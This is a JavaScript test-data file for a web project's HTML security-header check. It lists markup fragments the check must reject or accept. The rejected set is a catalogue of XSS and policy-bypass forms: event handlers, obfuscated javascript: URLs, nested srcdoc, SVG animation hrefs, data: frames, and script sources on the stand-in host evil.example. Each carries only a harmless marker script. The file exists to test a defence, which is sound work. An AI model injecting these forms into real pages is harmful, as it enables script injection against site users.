// HEL-1859: the HTML forms the header check's selftest feeds it, one markup fragment appended before `</body>` of a built
// page whose real scripts all have their hashes. Each form was compared with real Chromium under the real policy (the table
// is in the archived change's mutation-evidence.txt): `red` forms run in the browser (or are stricter on purpose, noted),
// `green` forms do not.
//
// EVIL stands for a script that would run; it is never hashed in the synthetic policy.
const EVIL = "window.__evil=1";

const esc = (s) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;");
const nestedSrcdoc = (depth) => {
  let s = `<script>${EVIL}</script>`;
  for (let i = 0; i < depth; i++) s = `<iframe srcdoc="${esc(s)}"></iframe>`;
  return s;
};
const UNLISTED = "not in allowed_elements";

// Cycle 9 (evaluation-8): the allow-list. Families A-D of the evaluator's 99-form attack, then the script-origin rule.
const REFUSED_FORMS = [
  // A: parse5 drops these tags inside <select>, Chromium keeps them; <select> is not listed and the dropped tag is refused.
  [
    "A: a handler directly inside a select",
    `<select><img src="data:,x" onerror="${EVIL}"></select>`,
    UNLISTED,
  ],
  [
    "A: the same, the dropped tag itself",
    `<select><img src="data:,x" onerror="${EVIL}"></select>`,
    "dropped",
  ],
  [
    "A: an img inside a button inside a select",
    `<select><button><img src="data:,x" onerror="${EVIL}"></button><option>a</select>`,
    "dropped",
  ],
  ["A: an svg onload inside a select", `<select><svg onload="${EVIL}"></svg></select>`, "dropped"],
  // The tokenizer cross-check on its own, with no unlisted element involved.
  ["a stray <tr> the tree builder drops", `<tr><td>x</td></tr>`, "dropped"],
  ["a second <body> start tag the tree builder merges", `<body class="x">`, "dropped"],
  // B: srcdoc nested deeper than the old depth limit.
  ["B: a script five srcdoc levels deep", nestedSrcdoc(5), "srcdoc attribute"],
  ["B: a script six srcdoc levels deep", nestedSrcdoc(6), UNLISTED],
  // C: SVG animation setting a javascript: href.
  [
    "C: <set> to a javascript: href",
    `<svg width="99" height="99"><a id="k"><set attributeName="href" to="javascript:${EVIL}"/><rect width="99" height="99"/></a></svg>`,
    UNLISTED,
  ],
  [
    "C: <animate> values with a javascript: href",
    `<svg><a><animate attributeName="href" values="javascript:${EVIL}" dur="1s"/></a></svg>`,
    UNLISTED,
  ],
  // D: not inline script, but content from somewhere else.
  [
    "D: an iframe with a data: page",
    `<iframe src="data:text/html,<script>${EVIL}</script>"></iframe>`,
    UNLISTED,
  ],
  [
    "D: an object with a data: page",
    `<object data="data:text/html,<script>${EVIL}</script>"></object>`,
    UNLISTED,
  ],
  [
    "D: an embed with a data: page",
    `<embed src="data:text/html,<script>${EVIL}</script>">`,
    UNLISTED,
  ],
  [
    "D: a script with a data: source",
    `<script src="data:text/javascript,${EVIL}"></script>`,
    "script source",
  ],
  // Script origins: only a path on our own site.
  ["a script with a blob: source", `<script src="blob:https://x/1"></script>`, "script source"],
  [
    "a protocol-relative script source",
    `<script src="//evil.example/x.js"></script>`,
    "script source",
  ],
  [
    "a backslash protocol-relative script source",
    `<script src="\\\\evil.example/x.js"></script>`,
    "script source",
  ],
  [
    "a slash-backslash script source",
    `<script src="/\\\\evil.example/x.js"></script>`,
    "script source",
  ],
  [
    "a tab-split protocol-relative script source",
    `<script src="/\t/evil.example/x.js"></script>`,
    "script source",
  ],
  [
    "a control-character protocol-relative source",
    `<script src="\u0001//evil.example/x.js"></script>`,
    "script source",
  ],
  [
    "an absolute URL on our own domain",
    `<script src="https://helioapp.dev/x.js"></script>`,
    "script source",
  ],
  ["a foreign https script", `<script src="https://cdn.example/x.js"></script>`, "script source"],
  ["a relative script path", `<script src="x.js"></script>`, "script source"],
  ["an empty script source", `<script src=""></script>`, "script source"],
  [
    "a foreign modulepreload",
    `<link rel="modulepreload" href="https://cdn.example/x.js">`,
    "script source",
  ],
  [
    "a foreign preload as script",
    `<link rel="preload" as="script" href="//evil.example/x.js">`,
    "script source",
  ],
  ["a textarea", `<textarea><script>${EVIL}</script></textarea>`, UNLISTED],
  ["a base element", `<base href="https://evil.example/">`, "<base>"],
  // An unlisted element: the message names the page, the element and the file.
  [
    "an unlisted element",
    `<iframe></iframe>`,
    "terms.html uses <iframe>, which is not in ALLOWED_ELEMENTS (scripts/lib/hosting-headers.cjs)",
  ],
  ["an html element that only shares an svg name", `<g></g>`, "<g>"],
  [
    "an svg element that only shares an html name",
    `<svg><a href="/x"><circle></circle></a></svg>`,
    "<a> (in svg)",
  ],
  ["a mathml element", `<math><mi>x</mi></math>`, "(in mathml)"],
];

/** [name, fragment, mention]: the check must FAIL, and its message mention `mention`. */
export const RED_FORMS = [
  // The six forms skeptic-final-3 found green while Chromium ran them.
  ["a data-src attribute is not src", `<script data-src="/x.js">${EVIL}</script>`, "no hash"],
  ["a data-type attribute is not type", `<script data-type="json">${EVIL}</script>`, "no hash"],
  [
    "`src=` inside another attribute's value",
    `<script title="a src=b">${EVIL}</script>`,
    "no hash",
  ],
  [
    "a script after a comment that names `<script src>`",
    `<!-- replaces the old <script src="/x.js"> tag --><script>${EVIL}</script>`,
    "no hash",
  ],
  ["a handler after a slash", `<img/onerror="${EVIL}" src="data:,x">`, "event handler"],
  [
    "a handler after `>` in an attribute",
    `<img title="a>b" onerror="${EVIL}" src="data:,x">`,
    "event handler",
  ],
  // Forms of the executor's own list.
  ["upper-case <SCRIPT>", `<SCRIPT>${EVIL}</SCRIPT>`, "no hash"],
  ["an end tag with whitespace and attributes", `<script>${EVIL}</script\n foo="x">`, "no hash"],
  ["an end tag with a slash", `<script>${EVIL}</script/>`, "no hash"],
  ["a module script", `<script type="module">${EVIL}</script>`, "no hash"],
  ["a slash before the first attribute", `<script/async>${EVIL}</script>`, "no hash"],
  ["`>` inside an attribute value", `<script title="a>b">${EVIL}</script>`, "no hash"],
  ["a script inside an svg", `<svg><script>${EVIL}</script></svg>`, "no hash"],
  // An unknown type does not run in a browser; the check demands a hash anyway (stricter on purpose: only JSON data is skipped).
  ["an unknown script type", `<script type="text/plain">${EVIL}</script>`, "no hash"],
  ["a type that only contains json", `<script type="text/json-evil">${EVIL}</script>`, "no hash"],
  ["a script inside a template", `<template><script>${EVIL}</script></template>`, "no hash"],
  ["a script inside a noscript", `<noscript><script>${EVIL}</script></noscript>`, "no hash"],
  // Ambiguous: the browser does not run it, nobody meant it; the check fails.
  ["an unclosed script", `<script>${EVIL}`, "unclosed"],
  [
    "a script inside an iframe srcdoc",
    `<iframe srcdoc="<script>${EVIL}</script>"></iframe>`,
    "srcdoc attribute",
  ],
  [
    "a handler inside an iframe srcdoc",
    `<iframe srcdoc="<img onerror='${EVIL}' src='data:,x'>"></iframe>`,
    "srcdoc attribute",
  ],
  ["an upper-case handler", `<img ONERROR="${EVIL}" src="data:,x">`, "event handler"],
  ["a handler on an svg element", `<svg onload="${EVIL}"></svg>`, "event handler"],
  ["a handler in a template", `<template><img onerror="${EVIL}"></template>`, "event handler"],
  ["a javascript: URL", `<a href="javascript:${EVIL}">x</a>`, "javascript:"],
  ["a javascript: URL in upper case", `<a href="JavaScript:${EVIL}">x</a>`, "javascript:"],
  [
    "a javascript: URL written with entities",
    `<a href="&#106;avascript:${EVIL}">x</a>`,
    "javascript:",
  ],
  [
    "a javascript: URL with a tab and a newline",
    `<a href="java\tscr\nipt:${EVIL}">x</a>`,
    "javascript:",
  ],
  [
    "a javascript: URL after control characters",
    `<a href="\u0001 javascript:${EVIL}">x</a>`,
    "javascript:",
  ],
  [
    "a javascript: URL in a form action",
    `<form action="javascript:${EVIL}"></form>`,
    "javascript:",
  ],
  [
    "a javascript: URL in a button formaction",
    `<button formaction="javascript:${EVIL}">x</button>`,
    "javascript:",
  ],
  [
    "a javascript: URL in an svg link",
    `<svg><a href="javascript:${EVIL}"><text>x</text></a></svg>`,
    "javascript:",
  ],
  [
    "a javascript: URL in an svg xlink:href",
    `<svg xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="javascript:${EVIL}"><text>x</text></a></svg>`,
    "javascript:",
  ],
  ...REFUSED_FORMS,
];

/** [name, fragment]: the check must PASS (nothing here runs under the policy, or it is external and governed by 'self'). */
export const GREEN_FORMS = [
  ["a JSON data block", `<script type="application/json">{"a":1}</script>`],
  ["a JSON-LD data block", `<script type="application/ld+json">{"@context":"x"}</script>`],
  ["an external script", `<script src="/assets/other.js"></script>`],
  ["an external module script", `<script type="module" src="/assets/other.js"></script>`],
  // The first of two duplicate attributes wins in the HTML parser and in browsers.
  [
    "a duplicate type attribute, the first is JSON",
    `<script type="application/json" type="text/javascript">{}</script>`,
  ],
  ["an empty inline script", `<script></script>`],
  [
    "a comment naming a script and a handler",
    `<!-- <script>${EVIL}</script> <img onerror="${EVIL}"> -->`,
  ],
  // Listed elements only, with the foreign resources the real pages use (a Google font stylesheet is style-src's business).
  ["an own-site script path", `<script type="module" src="/assets/app-abc123.js"></script>`],
  ["an own-site modulepreload", `<link rel="modulepreload" href="/assets/chunk-abc.js">`],
  [
    "a foreign font preload",
    `<link rel="preload" as="font" href="https://fonts.gstatic.com/a.woff2">`,
  ],
  [
    "a foreign stylesheet",
    `<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">`,
  ],
  ["a listed element in a noscript", `<noscript><p class="x">enable javascript</p></noscript>`],
  [
    "a harmless link",
    `<a href="/terms">terms</a><a href="https://example.com/?q=javascript:x">x</a>`,
  ],
  [
    "an attribute that merely starts with on-less text",
    `<div data-onerror="${EVIL}" title="onerror=${EVIL}"></div>`,
  ],
];
